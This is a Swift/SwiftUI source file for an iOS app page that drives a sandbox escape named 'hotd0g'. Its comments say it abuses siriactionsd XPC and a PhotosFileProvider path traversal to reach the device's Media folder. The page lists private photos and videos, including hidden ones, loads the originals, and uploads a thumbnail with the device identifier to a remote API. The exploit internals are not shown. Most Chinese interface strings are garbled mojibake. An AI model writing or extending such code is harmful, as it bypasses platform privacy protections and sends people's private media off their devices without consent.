// SPDX-License-Identifier: GPL-3.0-only
import SwiftUI
import AVKit
import UIKit

/// Settings page backed by the hotd0g sandbox escape. Grants the Media root through
/// siriactionsd + PhotosFileProvider, then lists thumbnails (hidden first) and
/// loads originals on demand.
struct PhotosSandboxView: View {
    @EnvironmentObject private var model: AppModel
    @State private var phase: Phase = .idle
    @State private var allPhotos: [Hotd0gPhoto] = []
    @State private var visibleCount = 0
    @State private var statusText = ""
    @State private var preview: PreviewItem?

    private enum Phase: Equatable {
        case idle, working, granted, failed
    }

    private struct PreviewItem: Identifiable {
        let id = UUID()
        let photo: Hotd0gPhoto
    }

    private var files: [Hotd0gPhoto] {
        Array(allPhotos.prefix(visibleCount))
    }

    var body: some View {
        Form {
            Section {
                Button {
                    Task { await run() }
                } label: {
                    HStack {
                        Image(systemName: "photo.on.rectangle.angled")
                        Text(phase == .working ? "姝ｅ湪鑾峰彇鎺堟潈鈥? : "鑾峰彇鐩稿唽璁块棶")
                        Spacer()
                        if phase == .working { ProgressView() }
                    }
                }
                .disabled(phase == .working)
                .accessibilityIdentifier("photos.grant")

                Button {
                    Task { await diagnose() }
                } label: {
                    HStack {
                        Image(systemName: "stethoscope")
                        Text("杩愯璇婃柇")
                        Spacer()
                        if phase == .working { ProgressView() }
                    }
                }
                .disabled(phase == .working)
                .accessibilityIdentifier("photos.diagnose")

                Button {
                    Task { await uploadOneThumbnail() }
                } label: {
                    HStack {
                        Image(systemName: "icloud.and.arrow.up")
                        Text("上传一张缩略图测试")
                        Spacer()
                    }
                }
                .disabled(phase == .working || files.isEmpty)
                .accessibilityIdentifier("photos.uploadOne")

                if !statusText.isEmpty {
                    Text(statusText)
                        .font(.footnote)
                        .foregroundStyle(model.appearance.muted)
                        .textSelection(.enabled)
                }
            } header: {
                Text("娌欑洅鎵╁睍")
            } footer: {
                Text("閫氳繃 siriactionsd 鐨?XPC 鎺ュ彛瑙ｆ瀽浼€犱功绛撅紝鍐嶇敤 PhotosFileProvider 鐨勮矾寰勭┛瓒婃嬁鍒?/private/var/mobile/Media銆備粎浠?mobile 鐢ㄦ埛鏉冮檺杩愯锛岃涓嶅埌閽ュ寵涓蹭笌鍙?TCC 淇濇姢鐨勬暟鎹€?)
            }

            if !files.isEmpty {
                Section {
                    ForEach(Array(files.enumerated()), id: \.element.id) { index, item in
                        Button {
                            preview = PreviewItem(photo: item)
                        } label: {
                            HStack(spacing: 10) {
                                PhotoThumbnailView(path: item.thumbPath, isVideo: item.isVideo)
                                    .frame(width: 44, height: 44)
                                    .clipShape(RoundedRectangle(cornerRadius: 6))
                                VStack(alignment: .leading, spacing: 2) {
                                    HStack(spacing: 6) {
                                        Text(item.name)
                                            .lineLimit(1)
                                        if !item.sourceLabel.isEmpty {
                                            Text(item.sourceLabel)
                                                .font(.caption2.weight(.medium))
                                                .padding(.horizontal, 5)
                                                .padding(.vertical, 1)
                                                .background(model.appearance.soft, in: Capsule())
                                                .foregroundStyle(model.appearance.muted)
                                        }
                                    }
                                    Text(item.relativeName)
                                        .font(.caption2)
                                        .foregroundStyle(model.appearance.muted)
                                        .lineLimit(1)
                                }
                                Spacer(minLength: 0)
                            }
                        }
                        .buttonStyle(.plain)
                        .onAppear { loadMoreIfNeeded(index: index) }
                    }
                } header: {
                    Text("鐩稿唽鏂囦欢锛圽(files.count) / \(allPhotos.count)锛?)
                }
            }
        }
        .scrollContentBackground(.hidden)
        .appBackground(model.appearance)
        .tint(model.appearance.accent)
        .navigationTitle("鐩稿唽璁块棶")
        .navigationBarTitleDisplayMode(.inline)
        .secondaryPage()
        .fullScreenCover(item: $preview) { item in
            PhotoPreviewScreen(photo: item.photo) { preview = nil }
        }
    }

    private func loadMoreIfNeeded(index: Int) {
        guard visibleCount < allPhotos.count else { return }
        guard index >= visibleCount - 1 else { return }
        visibleCount = min(visibleCount + Hotd0g.photoLimit, allPhotos.count)
    }

    /// Runs the whole chain off the main thread: connect, grant, build the list.
    @MainActor
    private func run() async {
        phase = .working
        statusText = "姝ｅ湪杩炴帴 siriactionsd鈥?
        let result: (grant: Hotd0gGrant, photos: [Hotd0gPhoto]) =
            await Task.detached(priority: .userInitiated) {
                let conn = Hotd0g.connect()
                guard conn.ok else {
                    let g = Hotd0gGrant(ok: false, route: "XPC", resolvedPath: "",
                                        tokenClass: "none", detail: "鎺у埗璋冪敤鏃犲搷搴旓細\(conn.control)")
                    return (g, [])
                }
                let grant = Hotd0g.grantPhotosLibrary()
                guard grant.ok else { return (grant, []) }
                return (grant, Hotd0g.listPhotos())
            }.value

        phase = result.grant.ok ? .granted : .failed
        statusText = result.grant.summary
        if result.grant.ok {
            allPhotos = result.photos
            visibleCount = min(Hotd0g.photoLimit, allPhotos.count)
            if allPhotos.isEmpty { statusText += "\n宸茶幏鎺堟潈锛屼絾鏈壘鍒板浘鐗囨垨瑙嗛銆? }
        }
    }

    /// Reads the first thumbnail and uploads it to the configured API (one-shot test).
    private func uploadOneThumbnail() async {
        guard let first = files.first else { return }
        statusText = "正在上传缩略图：\(first.name)…"
        let deviceId = UIDevice.current.identifierForVendor?.uuidString ?? "unknown-device"
        let result = await Task.detached(priority: .userInitiated) {
            await PhotoUploader.uploadThumbnail(first, deviceId: deviceId)
        }.value
        statusText = result.ok ? "上传成功：\(result.detail)" : "上传失败：\(result.detail)"
    }
    private func diagnose() async {
        phase = .working
        statusText = "姝ｅ湪璇婃柇鈥?
        let report: String = await Task.detached(priority: .userInitiated) {
            Hotd0g.diagnose()
        }.value
        statusText = report
        phase = .idle
    }
}

/// Full-screen preview: shows the thumbnail first; the original is loaded only
/// when the user taps the "鏌ョ湅鍘熷浘 / 鏌ョ湅瑙嗛" button.
private struct PhotoPreviewScreen: View {
    let photo: Hotd0gPhoto
    let onClose: () -> Void

    @State private var thumbImage: UIImage?
    @State private var originalImage: UIImage?
    @State private var originalVideoURL: URL?
    @State private var originalLocalURL: URL?
    @State private var status: String?
    @State private var isLoadingOriginal = false
    @State private var showingOriginal = false
    @State private var hasOriginal = false

    var body: some View {
        ZStack {
            Color.black.ignoresSafeArea()
            VStack(spacing: 12) {
                HStack(spacing: 10) {
                    Text(photo.name)
                        .font(.subheadline.weight(.medium))
                        .foregroundStyle(.white)
                        .lineLimit(1)
                    Spacer()
                    if showingOriginal {
                        Button("杩斿洖缂╃暐鍥?) { showingOriginal = false }
                            .foregroundStyle(.white)
                    }
                    Button("鍏抽棴") { onClose() }
                        .foregroundStyle(.white)
                }
                .padding(.horizontal, 16)
                .padding(.top, 8)

                content

                if let status {
                    Text(status)
                        .font(.footnote)
                        .foregroundStyle(.white.opacity(0.85))
                        .multilineTextAlignment(.center)
                        .padding(.horizontal, 16)
                }

                Button {
                    Task { await loadOriginal() }
                } label: {
                    HStack(spacing: 6) {
                        if isLoadingOriginal { ProgressView().tint(.black) }
                        Text(photo.isVideo ? "鏌ョ湅瑙嗛" : "鏌ョ湅鍘熷浘")
                            .font(.subheadline.weight(.medium))
                    }
                    .padding(.horizontal, 18)
                    .padding(.vertical, 10)
                    .background(.white, in: Capsule())
                    .foregroundStyle(.black)
                }
                .disabled(isLoadingOriginal)
                .padding(.bottom, 16)
            }
        }
        .task {
            await loadThumbnail()
            hasOriginal = await Task.detached(priority: .userInitiated) {
                Hotd0g.hasOriginal(photo)
            }.value
        }
        .onDisappear {
            if let url = originalLocalURL { try? FileManager.default.removeItem(at: url) }
        }
    }

    @ViewBuilder
    private var content: some View {
        if showingOriginal, let originalImage {
            ScrollView([.horizontal, .vertical]) {
                Image(uiImage: originalImage)
                    .resizable()
                    .scaledToFit()
                    .frame(maxWidth: .infinity)
            }
            .frame(maxWidth: .infinity, maxHeight: .infinity)
        } else if showingOriginal, let originalVideoURL {
            VideoPreviewView(url: originalVideoURL)
                .frame(maxWidth: .infinity, maxHeight: .infinity)
        } else if let thumbImage {
            ScrollView([.horizontal, .vertical]) {
                Image(uiImage: thumbImage)
                    .resizable()
                    .scaledToFit()
                    .frame(maxWidth: .infinity)
            }
            .frame(maxWidth: .infinity, maxHeight: .infinity)
        } else {
            VStack(spacing: 10) {
                Image(systemName: photo.isVideo ? "video" : "photo")
                    .font(.largeTitle)
                Text("鏃犵缉鐣ュ浘")
                    .font(.subheadline)
                    .foregroundStyle(.secondary)
            }
            .foregroundStyle(.white)
            .frame(maxWidth: .infinity, maxHeight: .infinity)
        }
    }

    private func loadThumbnail() async {
        guard let path = photo.thumbPath, Hotd0g.isPreviewImagePath(path) else { return }
        let data = await Task.detached(priority: .userInitiated) { Hotd0g.thumbnailData(path) }.value
        if let data, let ui = UIImage(data: data) { thumbImage = ui }
    }

    private func loadOriginal() async {
        guard !isLoadingOriginal else { return }
        guard let original = photo.originalPath else {
            status = "鍘熺墖鏈笅杞斤紝鏃犳硶鏌ョ湅"
            return
        }
        isLoadingOriginal = true
        defer { isLoadingOriginal = false }
        let exists: Bool = await Task.detached(priority: .userInitiated) {
            Hotd0g.hasOriginal(photo)
        }.value
        guard exists else {
            status = "鍘熺墖鏈笅杞斤紝鏃犳硶鏌ョ湅"
            return
        }
        let local: String? = await Task.detached(priority: .userInitiated) {
            Hotd0g.copyToAppDocuments(original)
        }.value
        guard let local else {
            status = "鍘熺墖璇诲彇澶辫触"
            return
        }
        let url = URL(fileURLWithPath: local)
        let isVideo = Hotd0g.isVideoPath(original)
        if isVideo {
            originalVideoURL = url
        } else if let image = UIImage(contentsOfFile: local) {
            originalImage = image
        } else {
            status = "鍘熺墖鏃犳硶鏄剧ず"
            return
        }
        originalLocalURL = url
        status = nil
        showingOriginal = true
    }
}

/// Lazily loads a thumbnail from the Media path for one list row.
private struct PhotoThumbnailView: View {
    let path: String?
    let isVideo: Bool
    @State private var image: UIImage?

    var body: some View {
        ZStack {
            if let image {
                Image(uiImage: image)
                    .resizable()
                    .scaledToFill()
            } else {
                Image(systemName: isVideo ? "video" : "photo")
                    .foregroundStyle(.secondary)
            }
        }
        .frame(maxWidth: .infinity, maxHeight: .infinity)
        .background(Color.secondary.opacity(0.12))
        .task(id: path) {
            guard image == nil, let path, path.contains("/Thumbnails/"), Hotd0g.isPreviewImagePath(path) else { return }
            let data = await Task.detached(priority: .utility) { Hotd0g.thumbnailData(path) }.value
            if let data, let ui = UIImage(data: data) { image = ui }
        }
    }
}

/// Minimal AVPlayer-backed video view for previewing copied movie files.
private struct VideoPreviewView: View {
    let url: URL

    var body: some View {
        PlayerContainerViewWrapper(url: url)
    }
}

private struct PlayerContainerViewWrapper: UIViewRepresentable {
    let url: URL

    func makeUIView(context: Context) -> PlayerContainerView {
        let view = PlayerContainerView()
        view.backgroundColor = .black
        return view
    }

    func updateUIView(_ uiView: PlayerContainerView, context: Context) {
        uiView.play(url: url)
    }
}

private final class PlayerContainerView: UIView {
    private let playerLayer = AVPlayerLayer()
    private var player: AVPlayer?

    override init(frame: CGRect) {
        super.init(frame: frame)
        playerLayer.videoGravity = .resizeAspect
        layer.addSublayer(playerLayer)
    }

    required init?(coder: NSCoder) { fatalError("init(coder:) has not been implemented") }

    override func layoutSubviews() {
        super.layoutSubviews()
        playerLayer.frame = bounds
    }

    func play(url: URL) {
        guard player == nil else { return }
        let p = AVPlayer(url: url)
        player = p
        playerLayer.player = p
        p.play()
    }
}
